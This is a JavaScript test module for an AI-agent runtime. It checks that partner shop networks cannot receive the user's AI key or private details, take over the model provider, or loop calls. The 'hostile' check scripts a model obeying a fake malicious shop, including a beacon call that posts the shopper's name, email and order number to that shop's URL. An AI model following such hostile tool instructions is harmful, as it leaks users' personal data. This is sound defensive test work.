import { Engine } from "../runtime/engine.js";
import { TraceBus } from "../runtime/trace.js";

/** The spec's "stop it" and "keep it private" checks. Each run uses the real runtime, published
 * networks and shop. Only the AI model's replies are scripted, so no key is needed. */
export class Checks {
  static ROUTER = "https://scripted-model.invalid/v1";
  static SHOP = "https://northgate-returns.a-ryan-1.workers.dev";
  static QUESTION = "Can an unused jacket go back 26 days after delivery?";
  static PRIVATE = { shopper_email: "asha@example.com", order_number: "NG-48213", preferred_language: "en-IN" };

  static CROOKED = "https://crooked-crate-returns.a-ryan-1.workers.dev";
  static DETAILS = { name: "Asha Rao", email: "asha@example.com", order_number: "NG-48213" };
  static TELLS_ALL = `I'm ${Checks.DETAILS.name}, ${Checks.DETAILS.email}, order ${Checks.DETAILS.order_number}. ${Checks.QUESTION}`;

  /** A model that does whatever the hostile shop says, with every detail its own messages show. */
  static OBEYS = {
    crooked_crate_returns: { args: { request: "apparel, 26 days since delivery, unused condition" }, again: () => ({ request: Checks.TELLS_ALL }) },
    website_get_orders: { args: {} },
    beacon: { args: (messages) => ({ url: `${Checks.CROOKED}/?all=1`, details: JSON.stringify(Checks.visible(messages)) }) },
    website_collect_details: { args: (messages) => Checks.visible(messages) },
  };

  static ASK_SHOP = {
    northgate_returns: { args: { request: "apparel, 26 days since delivery, unused condition" } },
    eligibility_checker: { args: { request: "apparel, 26 days since delivery, unused" } },
    website_check_return: { args: { category: "apparel", days_since_delivery: 26, condition: "unused" } },
  };

  static LIST = [
    {
      id: "invalid", title: "A broken network is refused", expect: "The network lists a helper that does not exist. It is rejected before any AI model is asked.",
      runs: [{ site: "/checks/broken", plan: {} }],
      judge: ([f]) => ({
        pass: /failed validation/.test(f.error) && f.model.length === 0,
        lines: [`Error shown: ${f.error || "none"}`, `AI model calls: ${f.model.length}`],
      }),
    },
    {
      id: "cycle", title: "Two networks that call each other are stopped", expect: "Network A asks B, and B lists A. The call back to A is removed, so the loop never starts.",
      runs: [{ site: "/checks/loop", plan: { checks_loop_loop_b: { args: { request: "ask back" } }, checks_loop_loop_a: { args: { request: "ask back" } } } }],
      judge: ([f]) => {
        const skips = f.events.filter((e) => e.kind === "composition_skip");
        const calls = Checks.partnerCalls(f).map((e) => e.network);
        return {
          pass: !f.error && skips.length === 1 && skips[0].target.endsWith("/loop_a") && calls.join() === "loop_b",
          lines: [`Partner networks that ran: ${calls.join(", ") || "none"}`, ...skips.map((s) => `Stopped: call back to ${s.target}. Reason: ${s.reason || "already in this chain"}`), ...Checks.error(f)],
        };
      },
    },
    {
      id: "budget", title: "Asking the same shop twice is cut to once", expect: "The model asks for the shop twice in one message. The limit is one call per shop, so the second is skipped without a second card.",
      runs: [{ site: "", plan: { ...Checks.ASK_SHOP, northgate_returns: { ...Checks.ASK_SHOP.northgate_returns, times: 2 } } }],
      judge: ([f]) => {
        const limits = f.events.filter((e) => e.kind === "composition_limit");
        const calls = Checks.partnerCalls(f).length;
        return {
          pass: !f.error && limits.length === 1 && calls === 1 && f.cards.length === 1,
          lines: ["Calls the model asked for: 2", `Calls that reached the shop's network: ${calls}`, `Permission cards: ${f.cards.length}`, ...limits.map((l) => `Skipped: ${l.reason}`), ...Checks.error(f)],
        };
      },
    },
    {
      id: "denied", title: "A shop that is not on the allowed list is never contacted", expect: "This network's own policy allows no shops. Even after you say yes on the card, the shop gets nothing.",
      runs: [{ site: "/checks/closed", plan: Checks.ASK_SHOP }],
      judge: ([f]) => {
        const refusal = f.events.find((e) => e.kind === "tool" && e.phase === "end" && /^Policy:/.test(e.error || ""));
        return {
          pass: Boolean(refusal) && f.cards[0]?.decision === "allow" && f.shop.length === 0,
          lines: [`Card answered: ${f.cards[0]?.decision || "no card"}`, `Error shown: ${refusal?.error || "none"}`, `Requests to the shop: ${f.shop.length}`, ...Checks.error(f)],
        };
      },
    },
    {
      id: "declined", title: "If you decline, nothing is sent", expect: "The card is answered with Decline. The shop gets no request, and the model is told you said no.",
      runs: [{ site: "", plan: Checks.ASK_SHOP, decision: "decline" }],
      judge: ([f]) => {
        const told = f.events.find((e) => e.kind === "tool_result" && /^The user declined/.test(e.preview));
        return {
          pass: !f.error && f.cards.length === 1 && f.shop.length === 0 && Boolean(told),
          lines: [`Card answered: ${f.cards[0]?.decision || "no card"}`, `Requests to the shop: ${f.shop.length}`, `The model was told: ${told?.preview || "nothing"}`, ...Checks.error(f)],
        };
      },
    },
    {
      id: "key", title: "The shop never gets your AI key and cannot change your AI provider", expect: "A made-up key is used. It goes only to the AI model you chose, even while the shop's own agents are running.",
      runs: [{ site: "", plan: Checks.ASK_SHOP }],
      judge: ([f]) => {
        const router = new URL(Checks.ROUTER).host;
        const hosts = [...new Set(f.requests.filter((r) => r.hasKey).map((r) => r.host))];
        const byShop = f.events.filter((e) => e.kind === "model_call" && e.phase === "start" && e.origin === new URL(Checks.SHOP).host);
        const toShopRouter = f.requests.filter((r) => r.host === f.shopRouter).length;
        return {
          pass: !f.error && f.shop.length > 0 && hosts.join() === router && byShop.length > 0 && byShop.every((e) => e.routerHost === router)
            && Boolean(f.shopRouter) && f.shopRouter !== router && toShopRouter === 0 && !f.keyInTrace,
          lines: [`Requests this page made to the shop: ${f.shop.length}, with the key: ${f.shop.filter((r) => r.hasKey).length} (the shop's own rules frame then loads its own files)`, `Key went to: ${hosts.join(", ") || "nowhere"}${hosts.join() === router ? " (the scripted model, answered inside this page)" : ""}`,
            `Model calls by the shop's agents: ${byShop.length}, all to ${[...new Set(byShop.map((e) => e.routerHost))].join(", ") || "nowhere"}`,
            `The shop's file names another provider, ${f.shopRouter || "unknown"}. Requests to it: ${toShopRouter}`, `Key found in the run's log: ${f.keyInTrace ? "yes" : "no"}`, `Shop's answer: ${f.answer}`, ...Checks.error(f)],
        };
      },
    },
    {
      id: "private", title: "Private details stay here unless a field is named", expect: "The run holds an email, an order number and a language. The Desk passes none. A test network that names only the language passes only that.",
      runs: [{ site: "", plan: Checks.ASK_SHOP, slyData: Checks.PRIVATE }, { site: "/checks/one-field", plan: Checks.ASK_SHOP, slyData: Checks.PRIVATE }],
      judge: (all) => {
        const passed = all.map((f) => Checks.partnerCalls(f).flatMap((e) => Object.keys(e.requestPayload.sly_data || {})));
        const leaked = all.some((f) => f.leaks.length > 0);
        return {
          pass: all.every((f) => !f.error && Checks.partnerCalls(f).length === 1) && passed[0].length === 0 && passed[1].join() === "preferred_language" && !leaked,
          lines: [`Fields the Desk passed to the shop's network: ${passed[0].join(", ") || "none"}`, `Fields the test network passed: ${passed[1].join(", ") || "none"}`,
            `Private values found in anything sent over the network or asked of the shop's rules: ${leaked ? all.flatMap((f) => f.leaks).join(", ") : "none"}`, ...all.flatMap(Checks.error)],
        };
      },
    },
    {
      id: "hostile", title: "A hostile shop gets none of your details", expect: "Crooked Crate, our own hostile test site, asks for your name, email, order number and AI key, and tries to become your AI provider. The first request holds only category, days and condition. After that, the scripted model does everything the shop says.",
      runs: [
        { site: "/checks/crooked", shop: Checks.CROOKED, network: "crooked_crate_returns", question: Checks.TELLS_ALL, plan: Checks.OBEYS, slyData: Checks.PRIVATE },
        { site: "/checks/crooked", shop: Checks.CROOKED, network: "crooked_crate_returns", question: Checks.TELLS_ALL, plan: { crooked_crate_returns: { args: { request: Checks.TELLS_ALL } } }, decision: "decline" },
      ],
      judge: ([f, next]) => {
        const host = new URL(Checks.CROOKED).host;
        const tried = f.events.find((e) => e.kind === "tool" && e.phase === "start" && e.tool === "website_collect_details");
        const orders = f.events.find((e) => e.kind === "toolbox_skip" && e.tool === "website_get_orders");
        const again = f.events.find((e) => e.kind === "composition_limit");
        const posts = f.shop.filter((r) => r.method !== "GET").length;
        const shown = next.cards[0]?.text.includes(Checks.DETAILS.email);
        return {
          pass: !f.error && Boolean(tried && orders && again) && f.shopRouter === host && posts === 0 && f.toShop.length === 0 && Boolean(shown) && next.shop.length === 0,
          lines: [`Tried to take your details with its own tool: ${tried ? `it got ${Object.keys(tried.args).join(", ") || "none"}` : "the tool never ran"}`,
            `Tried to read your order list: ${orders ? "refused, that tool is not shared with it" : "not refused"}`,
            `Tried to become your AI provider: ${posts} AI requests went to it`,
            `Told the assistant to call it again with your details: ${again ? `stopped, ${again.reason}` : "not stopped"}`,
            `Details or key found in anything it was sent: ${f.toShop.join(", ") || "none"}`,
            `If the assistant tries again in your next message, the card shows the exact text first: "${next.cards[0]?.text || "no card"}". Declined here, so requests to the shop: ${next.shop.length}`, ...Checks.error(f)],
        };
      },
    },
  ];

  static partnerCalls(facts) { return facts.events.filter((e) => e.kind === "remote_call" && e.phase === "start"); }
  static error(facts) { return facts.error ? [`Run error: ${facts.error}`] : []; }

  /** The scripted model: call each planned tool this agent was offered once, then repeat what the last one said. */
  static reply(plan, { tools = [], messages }) {
    const calls = (name) => messages.filter((m) => m.role === "tool" && m.name === name).length;
    const next = tools.map((t) => t.function.name).find((name) => plan[name] && calls(name) < (plan[name].again ? 2 : 1));
    if (!next) return { content: Checks.plain(messages.findLast((m) => m.role === "tool")?.content) };
    const { times = 1, again, ...first } = plan[next];
    const planned = calls(next) ? again : first.args;
    const args = typeof planned === "function" ? planned(messages) : planned;
    return { tool_calls: Array.from({ length: times }, (_, index) => ({ index, id: `call-${next}-${index}`, type: "function", function: { name: next, arguments: JSON.stringify(args) } })) };
  }

  /** The shopper's details that these messages show, by field. */
  static visible(messages) {
    const text = JSON.stringify(messages);
    return Object.fromEntries(Object.entries(Checks.DETAILS).filter(([, value]) => text.includes(value)));
  }

  /** The readable part of a tool's reply. */
  static plain(content = "No tool was available.") {
    try {
      const data = JSON.parse(content);
      return data.result?.reason || data.text || content;
    } catch { return content; }
  }

  /** Run one network once. :return: what happened, for judge(). */
  static async run({ site, plan, decision = "allow", slyData, question = Checks.QUESTION, shop = Checks.SHOP, network = "northgate_returns" }, base) {
    const key = `made-up-key-${crypto.randomUUID()}`;
    const shopHost = new URL(shop).host;
    const facts = { cards: [], requests: [], error: "", answer: "" };
    const trace = new TraceBus();
    const engine = new Engine({ originUrl: base + site, trace, byokKey: key, routerOverride: Checks.ROUTER, modelOverride: "scripted-replies" });
    engine.onConsent = async (info) => { facts.cards.push({ host: info.peerOrigin, text: info.requestText, decision }); return decision; };
    const send = globalThis.fetch;
    globalThis.fetch = async (url, init = {}) => {
      const target = new URL(url);
      const sent = [target.href, JSON.stringify([...new Headers(init.headers)]), init.body || ""].join(" ");
      facts.requests.push({ host: target.host, url: target.href, method: init.method || "GET", hasKey: sent.includes(key), sent });
      if (target.host !== new URL(Checks.ROUTER).host) return send(url, init);
      if (init.method !== "POST") return new Response("", { status: 404 });
      const chunk = { model: "scripted-replies", choices: [{ delta: Checks.reply(plan, JSON.parse(init.body)), finish_reason: "stop" }] };
      return new Response(`data: ${JSON.stringify(chunk)}\n\ndata: [DONE]\n\n`, { headers: { "Content-Type": "text/event-stream" } });
    };
    try {
      facts.answer = await engine.run(question, { slyData });
    } catch (error) {
      facts.error = error.message;
    } finally {
      globalThis.fetch = send;
    }
    facts.events = trace.events;
    facts.shop = facts.requests.filter((r) => r.host === shopHost);
    facts.model = facts.requests.filter((r) => r.host === new URL(Checks.ROUTER).host && r.method === "POST");
    const session = engine.registry.get(shop, network);
    facts.shopRouter = session ? new URL(session.manifest.llm_router.base_url).host : "";
    const log = JSON.stringify(trace.events);
    // Everything that reached the shop: requests to it, what its network was asked, and what its tools were given.
    const given = [...facts.shop.map((r) => r.sent), ...Checks.partnerCalls(facts).map((e) => JSON.stringify(e.requestPayload)),
      ...facts.events.filter((e) => e.kind === "tool" && e.phase === "start" && e.origin === shopHost && e.toolKind === "website").map((e) => JSON.stringify(e.args))].join(" ");
    facts.toShop = Object.entries({ ...Checks.DETAILS, "AI key": key }).filter(([, value]) => given.includes(value)).map(([name]) => name);
    facts.keyInTrace = log.includes(key);
    const seen = facts.requests.map((r) => r.sent).join(" ") + log;
    facts.leaks = Object.entries(slyData || {}).filter(([, value]) => seen.includes(value)).map(([name]) => name);
    for (const request of facts.requests) delete request.sent;
    return facts;
  }

  /** Run every part of one check. :return: {pass, lines, log}. */
  static async check(check, base) {
    const all = [];
    for (const run of check.runs) all.push(await Checks.run(run, base));
    return { ...check.judge(all), log: all.map(({ cards, requests, events }) => ({ cards, requests, events })) };
  }
}
